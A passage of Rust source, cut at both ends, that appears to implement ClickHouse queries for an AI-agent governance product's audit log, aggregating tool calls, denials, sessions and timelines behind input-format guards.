        // GROUP BY key is `tool` and we additionally surface
        // `uniqExact(session_id)` so the UI can show "this tool fired in
        // N distinct sessions". HAVING tool!='' drops events emitted
        // outside any tool execution (state transitions, agent
        // registrations).
        validate_dim_filters(dim)?;

        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if let Some(p) = project_id {
            if !p.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {p}"
                )));
            }
        }

        let mut conditions: Vec<String> = vec![format!("tenant_id = '{tenant_id}'")];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(p) = project_id {
            conditions.push(format!("project_id = '{p}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }

        let mut dim_sorted: Vec<(&String, &String)> = dim.iter().collect();
        dim_sorted.sort_by(|a, b| a.0.cmp(b.0));
        for (key, _) in &dim_sorted {
            self.ensure_dim_column_exists(key).await?;
            conditions.push(format!("dim_{key} = ?"));
        }

        // U2 fix round 1 — dry runs are not events or denies.
        conditions.push(CH_NOT_SIMULATION.to_string());
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let safe_limit = limit.min(200);
        let sql = format!(
            "SELECT \
               tool, \
               toUInt64(count())                          AS event_count, \
               toUInt64(countIf(outcome = 'blocked'))     AS denied_count, \
               toUInt64(uniqExact(session_id))            AS distinct_sessions, \
               toUnixTimestamp(max(ts))                   AS last_seen_ts \
             FROM audit_events \
             {where_clause} \
             GROUP BY tool \
             HAVING tool != '' \
             ORDER BY event_count DESC \
             LIMIT {safe_limit}",
        );

        let mut q = self.client.query(&sql);
        for (_, value) in &dim_sorted {
            q = q.bind(*value);
        }

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct CustomerToolUsageRowCh {
            tool: String,
            event_count: u64,
            denied_count: u64,
            distinct_sessions: u64,
            last_seen_ts: u32,
        }
        let rows = q
            .fetch_all::<CustomerToolUsageRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse tool aggregate: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| CustomerToolUsageRow {
                tool: r.tool,
                event_count: r.event_count,
                denied_count: r.denied_count,
                distinct_sessions: r.distinct_sessions,
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
            })
            .collect())
    }

    async fn list_user_tool_usage(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        agent_user_id: &str,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        limit: u32,
    ) -> Result<Vec<UserToolUsageRow>, AgentumError> {
        // US-5 (R2) — VERBATIM the `list_customer_tool_usage` aggregation, with
        // the customer `dim_<key>` filter swapped for a single
        // `agent_user_id = '<uuid>'` predicate. The id is a uuid5 (hex + `-`),
        // so the SAME hex/`-` guard the customer path applies to
        // `tenant_id`/`agent_id` keeps the string interpolation injection-safe.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if !agent_user_id
            .chars()
            .all(|c| c.is_ascii_hexdigit() || c == '-')
        {
            return Err(AgentumError::AuditQuery(format!(
                "invalid agent_user_id format: {agent_user_id}"
            )));
        }

        let mut conditions: Vec<String> = vec![
            format!("tenant_id = '{tenant_id}'"),
            format!("agent_user_id = '{agent_user_id}'"),
        ];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }
        // TELEM-1: restrict to tool-call DECISION rows. Without this the
        // GROUP BY sweeps every audit row with a non-empty `tool`, which meant:
        //   * model names and API paths surfaced AS TOOLS (`llm_prompt_observed`
        //     puts `gpt-4o` / `/responses` in `tool`; `llm_call`/`llm_end` put
        //     `chat.completion` there), and
        //   * each block was paired with an observation row stamped
        //     `outcome='allowed'`, so `event_count - denied_count` reported a
        //     fully-blocked tool as half-allowed.
        // Applied in the WHERE (not just the counters) so `distinct_sessions` and
        // `last_seen_ts` are decision-based too.
        conditions.push(format!(
            "event_type IN ({})",
            TOOL_CALL_DECISION_EVENT_TYPES
                .iter()
                .map(|t| format!("'{t}'"))
                .collect::<Vec<_>>()
                .join(", ")
        ));

        // U2 fix round 1 — dry runs are not events or denies.
        conditions.push(CH_NOT_SIMULATION.to_string());
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let safe_limit = limit.min(200);
        let sql = format!(
            // `event_count` is the number of DECISIONS about this tool (allows +
            // denies), NOT the number of audit rows mentioning it. Callers derive
            // allowed = event_count - denied_count, which is exact under this
            // predicate. NUANCE: an Observe-mode would-block
            // (`llm_tool_call_blocked` with `outcome='observed'`) counts here but
            // not in `denied_count`, so it reads as allowed — which is literally
            // true in Observe, where the call proceeded.
            "SELECT \
               tool, \
               toUInt64(count())                          AS event_count, \
               toUInt64(countIf(outcome = 'blocked'))     AS denied_count, \
               toUInt64(uniqExact(session_id))            AS distinct_sessions, \
               toUnixTimestamp(max(ts))                   AS last_seen_ts \
             FROM audit_events \
             {where_clause} \
             GROUP BY tool \
             HAVING tool != '' \
             ORDER BY event_count DESC \
             LIMIT {safe_limit}",
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct UserToolUsageRowCh {
            tool: String,
            event_count: u64,
            denied_count: u64,
            distinct_sessions: u64,
            last_seen_ts: u32,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<UserToolUsageRowCh>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!("clickhouse user tool aggregate: {e}"))
            })?;

        Ok(rows
            .into_iter()
            .map(|r| UserToolUsageRow {
                tool: r.tool,
                event_count: r.event_count,
                denied_count: r.denied_count,
                distinct_sessions: r.distinct_sessions,
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
            })
            .collect())
    }

    async fn user_hourly_histogram(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        agent_user_id: &str,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
    ) -> Result<[u64; 24], AgentumError> {
        // US-5 (R2) — peak-time histogram: `toHour(ts)` group-by, same guard as
        // `list_user_tool_usage`. Missing hours default to 0.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if !agent_user_id
            .chars()
            .all(|c| c.is_ascii_hexdigit() || c == '-')
        {
            return Err(AgentumError::AuditQuery(format!(
                "invalid agent_user_id format: {agent_user_id}"
            )));
        }

        let mut conditions: Vec<String> = vec![
            format!("tenant_id = '{tenant_id}'"),
            format!("agent_user_id = '{agent_user_id}'"),
        ];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let sql = format!(
            "SELECT \
               toUInt8(toHour(ts))    AS hour, \
               toUInt64(count())      AS event_count \
             FROM audit_events \
             {where_clause} \
             GROUP BY hour",
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct HourRow {
            hour: u8,
            event_count: u64,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<HourRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse user histogram: {e}")))?;

        let mut out = [0u64; 24];
        for r in rows {
            if (r.hour as usize) < 24 {
                out[r.hour as usize] = r.event_count;
            }
        }
        Ok(out)
    }

    async fn user_majority_customers(
        &self,
        tenant_id: &str,
        agent_id: &str,
        since: DateTime<Utc>,
        customer_col: &str,
    ) -> Result<HashMap<String, String>, AgentumError> {
        // US-5 (R3) — per-user majority customer value, cloned from the
        // customer-resolution aggregates (`session_governed_tiers` /
        // `count_user_activity`). `customer_col` is a caller-built
        // `dim_<sanitized>` name — re-validated with `ch_column_safe` as
        // defence-in-depth before interpolation. `tenant_id`/`agent_id` get the
        // same hex/`-` guard as the sibling aggregates; `since` binds as a unix
        // timestamp via `toDateTime`, not an injection vector.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // US-7d-1 (scoping): guard + require agent_id so the aggregate is
        // per-agent, matching the per-agent caller (no cross-agent bleed).
        if !agent_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid agent_id format: {agent_id}"
            )));
        }
        if !ch_column_safe(customer_col) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid customer column: {customer_col}"
            )));
        }
        // The tenant may never have materialised the declared customer column;
        // return empty rather than error so the materialiser degrades to "fill
        // nothing" instead of logging a hard failure every tick.
        if self.column_type(customer_col).await?.is_none() {
            return Ok(HashMap::new());
        }
        // Majority = the most-frequent non-empty value per user. `topK(1)` over
        // the window yields the mode; `toString(...)` forces a plain String out
        // of the `LowCardinality(String)` dim column (the RowBinary decoder
        // otherwise mis-reads it as ""). `agent_user_id` is `Nullable(String)`
        // — project it through `ifNull(...,'')` and drop the empty group.
        let sql = format!(
            "SELECT \
               ifNull(agent_user_id, '')                                   AS agent_user_id, \
               toString(topK(1)({customer_col})[1])                        AS customer \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND agent_id = '{agent_id}' \
               AND ts >= toDateTime({}) \
               AND agent_user_id != '' \
               AND {customer_col} != '' \
             GROUP BY agent_user_id",
            since.timestamp()
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct MajorityRow {
            agent_user_id: String,
            customer: String,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<MajorityRow>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!("clickhouse user majority customer: {e}"))
            })?;

        let mut out = HashMap::new();
        for r in rows {
            if !r.agent_user_id.is_empty() && !r.customer.is_empty() {
                out.insert(r.agent_user_id, r.customer);
            }
        }
        Ok(out)
    }

    async fn list_observed_tool_calls(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        project_id: Option<&str>,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        limit: u32,
    ) -> Result<Vec<ObservedToolCallRow>, AgentumError> {
        // GOVERNED-CAPABILITY-LIFECYCLE Phase 1 — same GROUP BY `tool` shape as
        // `list_customer_tool_usage`, but the result is restricted to the
        // canonical tool-CALL event types (`TOOL_CALL_EVENT_TYPES`). This is
        // the promote-candidate source: every row is provably a real tool
        // invocation, so model names and governance verbs never appear.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if let Some(p) = project_id {
            if !p.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {p}"
                )));
            }
        }

        let mut conditions: Vec<String> = vec![format!("tenant_id = '{tenant_id}'")];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(p) = project_id {
            conditions.push(format!("project_id = '{p}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }

        // Restrict to the canonical tool-CALL event types. The set is a
        // compile-time const of safe snake_case literals (no caller input), so
        // a quoted IN-list is safe to interpolate.
        let event_type_in = TOOL_CALL_EVENT_TYPES
            .iter()
            .map(|e| format!("'{e}'"))
            .collect::<Vec<_>>()
            .join(", ");
        conditions.push(format!("event_type IN ({event_type_in})"));

        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let safe_limit = limit.min(200);
        let sql = format!(
            "SELECT \
               tool, \
               toUInt64(count())                          AS event_count, \
               toUInt64(countIf(outcome = 'blocked'))     AS denied_count, \
               toUInt64(uniqExact(session_id))            AS distinct_sessions, \
               toUnixTimestamp(max(ts))                   AS last_seen_ts \
             FROM audit_events \
             {where_clause} \
             GROUP BY tool \
             HAVING tool != '' \
             ORDER BY event_count DESC \
             LIMIT {safe_limit}",
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct ObservedToolCallRowCh {
            tool: String,
            event_count: u64,
            denied_count: u64,
            distinct_sessions: u64,
            last_seen_ts: u32,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<ObservedToolCallRowCh>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!("clickhouse observed-tool-call aggregate: {e}"))
            })?;

        Ok(rows
            .into_iter()
            .map(|r| ObservedToolCallRow {
                tool: r.tool,
                event_count: r.event_count,
                denied_count: r.denied_count,
                distinct_sessions: r.distinct_sessions,
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
            })
            .collect())
    }

    async fn list_observed_tool_calls_grouped(
        &self,
        tenant_id: &str,
        agent_ids: &[String],
        limit_per_agent: u32,
    ) -> Result<Vec<GroupedObservedToolCallRow>, AgentumError> {
        // GOV-4 — the workspace roll-up: the SAME tool-CALL event-type
        // restriction + `tool != ''` filter as `list_observed_tool_calls`, but
        // GROUP BY `(agent_id, tool)` over an `agent_id IN (...)` list so a
        // whole workspace resolves in ONE ClickHouse round-trip instead of the
        // per-agent N+1 fan-out.
        if agent_ids.is_empty() {
            return Ok(Vec::new());
        }
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        for a in agent_ids {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }

        // `agent_ids` are UUID-shaped (validated above), so a quoted IN-list is
        // safe to interpolate. `TOOL_CALL_EVENT_TYPES` is a compile-time const.
        let agent_in = agent_ids
            .iter()
            .map(|a| format!("'{a}'"))
            .collect::<Vec<_>>()
            .join(", ");
        let event_type_in = TOOL_CALL_EVENT_TYPES
            .iter()
            .map(|e| format!("'{e}'"))
            .collect::<Vec<_>>()
            .join(", ");

        // Cap the total row count defensively: at most `limit_per_agent` (≤200)
        // distinct tools per agent, times the number of agents in the batch.
        let per_agent = limit_per_agent.clamp(1, 200) as u64;
        let safe_limit = per_agent.saturating_mul(agent_ids.len() as u64);
        let sql = format!(
            "SELECT \
               agent_id, \
               tool, \
               toUInt64(count())                          AS event_count, \
               toUInt64(countIf(outcome = 'blocked'))     AS denied_count, \
               toUInt64(uniqExact(session_id))            AS distinct_sessions, \
               toUnixTimestamp(max(ts))                   AS last_seen_ts \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND agent_id IN ({agent_in}) \
               AND event_type IN ({event_type_in}) \
             GROUP BY agent_id, tool \
             HAVING tool != '' \
             ORDER BY agent_id, event_count DESC \
             LIMIT {safe_limit}",
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct GroupedRowCh {
            agent_id: String,
            tool: String,
            event_count: u64,
            denied_count: u64,
            distinct_sessions: u64,
            last_seen_ts: u32,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<GroupedRowCh>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!(
                    "clickhouse grouped observed-tool-call aggregate: {e}"
                ))
            })?;

        Ok(rows
            .into_iter()
            .map(|r| GroupedObservedToolCallRow {
                agent_id: r.agent_id,
                tool: r.tool,
                event_count: r.event_count,
                denied_count: r.denied_count,
                distinct_sessions: r.distinct_sessions,
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
            })
            .collect())
    }

    async fn list_observed_mcp_servers(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        project_id: Option<&str>,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        limit: u32,
    ) -> Result<Vec<ObservedMcpServerRow>, AgentumError> {
        // GOVERNED-CAPABILITY-LIFECYCLE Phase 4 W13 — the MCP analogue of
        // `list_observed_tool_calls`: same tool-CALL event-type restriction, but
        // GROUP BY the W14 `mcp_server_id` column + `tool` and require a
        // non-empty server id, so every row is a real, canonically identified
        // MCP server call (never a wire-form alias, never a governance verb).
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(a) = agent_id {
            if !a.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
        }
        if let Some(p) = project_id {
            if !p.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {p}"
                )));
            }
        }

        let mut conditions: Vec<String> = vec![format!("tenant_id = '{tenant_id}'")];
        if let Some(a) = agent_id {
            conditions.push(format!("agent_id = '{a}'"));
        }
        if let Some(p) = project_id {
            conditions.push(format!("project_id = '{p}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }

        // Same compile-time-const tool-CALL event-type filter as
        // `list_observed_tool_calls` (no caller input → safe to interpolate).
        let event_type_in = TOOL_CALL_EVENT_TYPES
            .iter()
            .map(|e| format!("'{e}'"))
            .collect::<Vec<_>>()
            .join(", ");
        conditions.push(format!("event_type IN ({event_type_in})"));
        // W14 — only rows with a derived canonical server id are MCP candidates.
        conditions.push("mcp_server_id != ''".to_string());

        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let safe_limit = limit.min(200);
        let sql = format!(
            "SELECT \
               mcp_server_id                              AS server_id, \
               tool, \
               toUInt64(count())                          AS call_count, \
               toUInt64(countIf(outcome = 'blocked'))     AS denied_count, \
               toUnixTimestamp(max(ts))                   AS last_seen_ts \
             FROM audit_events \
             {where_clause} \
             GROUP BY mcp_server_id, tool \
             HAVING server_id != '' \
             ORDER BY call_count DESC \
             LIMIT {safe_limit}",
        );

        #[derive(serde::Deserialize, clickhouse::Row)]
        struct ObservedMcpServerRowCh {
            server_id: String,
            tool: String,
            call_count: u64,
            denied_count: u64,
            last_seen_ts: u32,
        }
        let rows = self
            .client
            .query(&sql)
            .fetch_all::<ObservedMcpServerRowCh>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!("clickhouse observed-mcp-server aggregate: {e}"))
            })?;

        Ok(rows
            .into_iter()
            .map(|r| ObservedMcpServerRow {
                server_id: r.server_id,
                tool: r.tool,
                call_count: r.call_count,
                denied_count: r.denied_count,
                last_seen_at: DateTime::<Utc>::from_timestamp(r.last_seen_ts as i64, 0)
                    .unwrap_or_else(Utc::now),
            })
            .collect())
    }

    async fn query_timeline(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        from: DateTime<Utc>,
        to: DateTime<Utc>,
        bucket: TimelineBucketWidth,
        allowed_projects: &[String],
    ) -> Result<Vec<TimelineBucket>, AgentumError> {
        // UUID-shape guards on every interpolated identifier — same boundary
        // the `query` / `count` CH builders use (the clickhouse driver does
        // not parameterize WHERE predicates here).
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        let mut conditions: Vec<String> = vec![format!("tenant_id = '{tenant_id}'")];
        if let Some(aid) = agent_id {
            if !aid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {aid}"
                )));
            }
            conditions.push(format!("agent_id = '{aid}'"));
        }
        // `from`/`to` bind as unix timestamps via `toDateTime`, not an
        // injection vector.
        conditions.push(format!("ts >= toDateTime({})", from.timestamp()));
        conditions.push(format!("ts <= toDateTime({})", to.timestamp()));
        // Project narrowing — non-empty slice → `project_id IN ('a',...)`.
        // Each id is UUID-shape validated before interpolation. Empty slice
        // means tenant/workspace-wide access (no predicate).
        if !allowed_projects.is_empty() {
            let mut quoted: Vec<String> = Vec::with_capacity(allowed_projects.len());
            for p in allowed_projects {
                if !p.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid project_id format: {p}"
                    )));
                }
                quoted.push(format!("'{p}'"));
            }
            conditions.push(format!("project_id IN ({})", quoted.join(",")));
        }

        // Bucket dispatch — `toStartOfHour/Day/Week(ts)` in place of Postgres
        // `date_trunc`. The result is rendered with `formatDateTime(...,
        // '%Y-%m-%d %H:%i:%S')` so the `bucket` string matches the shape the
        // Postgres `date_trunc(...)::text` path emitted (frontend `ts` field
        // unchanged). Week uses mode 1 (Monday start) to match Postgres
        // `date_trunc('week', ...)`.
        //
        // NOTE: the minute token is `%i`, NOT `%M`. In ClickHouse
        // `formatDateTime`, `%M` is the full MONTH NAME — using it in the
        // minute slot rendered malformed labels like `2026-06-30 17:June:00`
        // (P4-A1). Counts were always correct; this is a label-only fix.
        let trunc = match bucket {
            TimelineBucketWidth::Hour => "toStartOfHour(ts)".to_string(),
            TimelineBucketWidth::Day => "toStartOfDay(ts)".to_string(),
            TimelineBucketWidth::Week => "toDateTime(toStartOfWeek(ts, 1))".to_string(),
        };

        // U2 fix round 1 — dry runs are not events or denies.
        conditions.push(CH_NOT_SIMULATION.to_string());
        let where_clause = conditions.join(" AND ");
        let sql = format!(
            "SELECT formatDateTime({trunc}, '%Y-%m-%d %H:%i:%S') AS bucket, \
             toInt64(count(*)) AS events, \
             toFloat64(COALESCE(avg(risk_score), 0.0)) AS avg_risk, \
             toInt64(countIf(outcome = 'blocked')) AS denies, \
             toInt64(countIf(event_type = 'data_redacted')) AS data_redacted \
             FROM audit_events \
             WHERE {where_clause} \
             GROUP BY bucket ORDER BY bucket ASC LIMIT 720"
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct TimelineRowCh {
            bucket: String,
            events: i64,
            avg_risk: f64,
            denies: i64,
            data_redacted: i64,
        }

        let rows: Vec<TimelineRowCh> =
            self.client
                .query(&sql)
                .fetch_all::<TimelineRowCh>()
                .await
                .map_err(|e| AgentumError::AuditQuery(format!("clickhouse timeline: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| TimelineBucket {
                bucket: r.bucket,
                events: r.events,
                avg_risk: r.avg_risk,
                denies: r.denies,
                data_redacted: r.data_redacted,
            })
            .collect())
    }

    async fn query_timeline_refined(
        &self,
        filter: &AuditRefinedFilter<'_>,
        facets: &AuditTimelineFacets<'_>,
        bucket: TimelineBucketWidth,
    ) -> Result<Vec<RefinedTimelineBucket>, AgentumError> {
        // Tenant isolation is not optional on an aggregate: refuse a filter
        // without a tenant predicate rather than scanning every tenant.
        if filter.tenant_id.is_none() {
            return Err(AgentumError::AuditQuery(
                "timeline requires a tenant_id".to_string(),
            ));
        }
        let (dim_sorted, mut conditions, refine_text) = self.refined_where(filter).await?;
        conditions.extend(ch_timeline_facet_conditions(facets)?);
        let settings = filter
            .refine
            .map(ch_feed_refine_settings)
            .unwrap_or_default();
        let sql = ch_timeline_refined_sql(&conditions, bucket, &settings);

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct RefinedTimelineRowCh {
            bucket: String,
            events: i64,
            avg_risk: f64,
            denies: i64,
            flagged: i64,
            data_redacted: i64,
        }

        let mut q = self.client.query(&sql);
        for (_, value) in &dim_sorted {
            q = q.bind(*value);
        }
        if let Some(ref text) = refine_text {
            q = q.bind(text.as_str());
        }
        let rows: Vec<RefinedTimelineRowCh> = q
            .fetch_all::<RefinedTimelineRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse refined timeline: {e}")))?;
        Ok(rows
            .into_iter()
            .map(|r| RefinedTimelineBucket {
                bucket: r.bucket,
                events: r.events,
                avg_risk: r.avg_risk,
                denies: r.denies,
                flagged: r.flagged,
                data_redacted: r.data_redacted,
            })
            .collect())
    }

    async fn query_session_events(
        &self,
        session_id: &str,
        after: Option<&str>,
        limit: i64,
    ) -> Result<Vec<SessionAuditEvent>, AgentumError> {
        // `session_id` is operator-supplied; guard via ch_string_safe (it is
        // not strictly UUID-shaped — SDK sessions may carry free-form ids).
        if !ch_string_safe(session_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid session_id format: {session_id}"
            )));
        }
        let mut conditions: Vec<String> = vec![format!("session_id = '{session_id}'")];
        if let Some(after_id) = after {
            if !ch_string_safe(after_id) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid cursor format: {after_id}"
                )));
            }
            conditions.push(format!("event_id > '{after_id}'"));
        }
        // Clamp + sanitise the limit. The handler already clamps to a sane
        // page size; bound it again here so a hostile direct caller cannot
        // request an unbounded scan.
        let safe_limit = limit.clamp(1, 10_000);
        let where_clause = conditions.join(" AND ");
        // `ts` is a CH `DateTime` (u32 seconds). Render it to the same RFC-ish
        // text the Postgres `ts` TEXT column held so the response `ts` field
        // shape is unchanged. `rule_id` is `Nullable(String)`; project through
        // `ifNull(...,'')` to a non-nullable column for the RowBinary reader.
        // Minute token is `%i` (ClickHouse `%M` is the full month name — same
        // root cause as the timeline `%M`/`%i` bug above, P4-A1).
        let sql = format!(
            "SELECT \
                event_id, \
                event_type, \
                formatDateTime(ts, '%Y-%m-%dT%H:%i:%SZ') AS ts, \
                agent_id, \
                session_id, \
                actor, \
                tool, \
                resource, \
                outcome, \
                ifNull(rule_id, '') AS rule_id, \
                toFloat64(risk_score) AS risk_score, \
                detail \
             FROM audit_events \
             WHERE {where_clause} \
             ORDER BY ts ASC, event_id ASC \
             LIMIT {safe_limit}"
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct SessionEventRowCh {
            event_id: String,
            event_type: String,
            ts: String,
            agent_id: String,
            session_id: String,
            actor: String,
            tool: String,
            resource: String,
            outcome: String,
            rule_id: String,
            risk_score: f64,
            detail: String,
        }

        let rows: Vec<SessionEventRowCh> = self
            .client
            .query(&sql)
            .fetch_all::<SessionEventRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse session events: {e}")))?;

        Ok(rows
            .into_iter()
            .map(|r| SessionAuditEvent {
                event_id: r.event_id,
                event_type: r.event_type,
                ts: r.ts,
                agent_id: r.agent_id,
                session_id: r.session_id,
                actor: r.actor,
                tool: r.tool,
                resource: r.resource,
                outcome: r.outcome,
                rule_id: r.rule_id,
                risk_score: r.risk_score,
                detail: r.detail,
            })
            .collect())
    }

    async fn query_session_cost_details(
        &self,
        session_id: &str,
        tenant_id: Option<&str>,
    ) -> Result<Vec<String>, AgentumError> {
        if !ch_string_safe(session_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid session_id format: {session_id}"
            )));
        }
        let tenant_clause = match tenant_id {
            Some(tenant) => {
                if !ch_string_safe(tenant) {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid tenant_id format: {tenant}"
                    )));
                }
                format!("AND tenant_id = '{tenant}' ")
            }
            None => String::new(),
        };
        let sql = format!(
            "SELECT detail FROM audit_events \
             WHERE session_id = '{session_id}' \
               {tenant_clause}\
               AND event_type = 'llm_call' \
               AND outcome = 'usage'"
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct DetailRowCh {
            detail: String,
        }

        let rows: Vec<DetailRowCh> = self
            .client
            .query(&sql)
            .fetch_all::<DetailRowCh>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("clickhouse session cost: {e}")))?;

        Ok(rows.into_iter().map(|r| r.detail).collect())
    }

    async fn posture_series(
        &self,
        tenant_id: &str,
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        window_secs: u64,
        bucket_secs: u64,
    ) -> Result<Vec<PostureSeriesBucket>, AgentumError> {
        if !ch_string_safe(tenant_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if let Some(ws) = workspace_id {
            if !ch_string_safe(ws) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid workspace_id format: {ws}"
                )));
            }
        }
        if let Some(p) = project_id {
            if !ch_string_safe(p) {
